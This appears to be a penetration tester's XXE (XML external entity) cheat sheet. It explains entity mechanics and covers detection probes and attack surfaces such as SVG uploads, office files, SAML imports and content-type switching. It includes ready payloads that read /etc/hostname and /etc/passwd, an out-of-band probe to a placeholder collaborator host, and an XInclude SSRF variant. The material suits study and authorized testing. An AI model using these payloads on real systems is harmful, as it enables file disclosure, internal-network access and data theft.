# Detection and attack surface

Distilled from notes 01, 03, 04, 05, 06, 11, 12, 13, 15, 19. Paraphrased. Where XML parsers hide and how to confirm one resolves external entities.

## Entity primer (what you're abusing)
- **General entity** `<!ENTITY name "val">` -> referenced `&name;` in the document body.
- **External general entity** `<!ENTITY name SYSTEM "URI">` -> parser fetches the URI, substitutes its content.
- **Parameter entity** `<!ENTITY % name ...>` -> referenced `%name;` **only inside the DTD**. The primitive behind blind + error-based XXE.
- **SYSTEM vs PUBLIC** near-synonyms: `<!ENTITY x PUBLIC "any id" "URL">`.
- Rules that shape every advanced chain (note 12): a general entity can only reference TEXT, not a `SYSTEM` id; parameter entities can concatenate text into other declarations (the "evil.dtd" trick); you cannot reference a parameter entity within the same internal-subset declaration that defines it (hence external DTDs host the indirection); a hybrid internal+external DTD may REDEFINE an externally-declared entity (the local-DTD/error chains).
- SYSTEM URI schemes seen: `file://`, `http(s)://`, `ftp://`, `gopher://`, `jar:` (Java), `netdoc:` (Java), `data:`, `php://...`, `expect://`.

## Detection probes
1. **Reflected internal entity:** `<!DOCTYPE r [<!ENTITY test "INJECTED">]>` then `&test;` in a field that echoes. Expansion -> entities processed.
2. **External entity file read:** swap to `SYSTEM "file:///etc/hostname"` (clean one-line file; avoid `/etc/passwd` first - newlines/`:` are fine but `<`/`&` abort).
3. **OOB parameter-entity probe (blind):** `<!DOCTYPE r [<!ENTITY % x SYSTEM "http://COLLAB"> %x;]>` -> DNS/HTTP hit = resolves external entities with no reflection. Use `%` when `&` is filtered.
4. **Content-type pivot:** switch JSON/form `Content-Type` to `application/xml`/`text/xml`, convert the body to XML under one `<root>`. A parse error ("structures must start and end within the same entity") confirms XML parsing (Intigriti: Burp match&replace rule, note 04).
5. **Test each data node** individually - any field may be the reflected sink.

## Attack surface catalog
- **Declared XML / SOAP / RPC** bodies; **RSS/Atom** feeds (note 06: entity in `<title>`).
- **File uploads (XML-based):**
  - **SVG** (image upload/avatar/logo; converters SVG->PNG/PDF, thumbnailers, rasterizers). svglib/lxml CVE-2020-10799 (note 13). Payload: `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>` + `<text>&xxe;</text>`.
  - **DOCX/XLSX/PPTX** = ZIP of XML. Unzip, inject a DOCTYPE+entity into `word/document.xml` / `xl/workbook.xml` / `xl/sharedStrings.xml` / `ppt/presentation.xml` / `[Content_Types].xml`, rezip. XLSX: rebuild with `zip -u` (NOT 7z) or the magic bytes break (valid = "Microsoft Excel 2007+"). Tools: oxml_xxe, XXElixir, docem (note 05).
  - PDF/SVG **metadata**, GPX/KML, **HL7 C-CDA** and other domain imports (note 15 drchrono).
- **JSON/form endpoints with content negotiation** (Spring/Express/Laravel) - the single highest-value "hidden" surface.
- **SAML/SSO** metadata upload or import-by-URL (notes 12, 19; Spring Security CVE-2023-34034/CVE-2024-22257).
- **Preview / conversion / import / "validate"** features that parse then render parsed content = instant in-band reflection channel. Weaponize the app's own downloadable template (note 15).

## Recon tells
- Canarytoken office doc that does NOT alert -> likely a command-line parser (Apache POI/openpyxl/EPPlus), fewer restrictions, good XXE candidate (note 03).
- Product fingerprint matters: known-product XXE CVEs (PeopleSoft, WebLogic, GeoNetwork, Grav, LocalS3) have public PoCs - fingerprint then reuse (notes 12, 17).
- Java stack -> try `jar:` and `netdoc:` schemes (note 06).

## XInclude (when you can't control the DOCTYPE)
App embeds your data into a server-side XML doc (e.g. a backend SOAP request) so you can't add a DOCTYPE. Use XInclude in any single data value:
```
<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></x>
```
`parse="text"` reads non-XML files as plaintext (avoids parse errors). `href="http://internal/"` = SSRF. No DOCTYPE, so it also bypasses DOCTYPE-stripping filters (notes 01, 03, 05, 11).
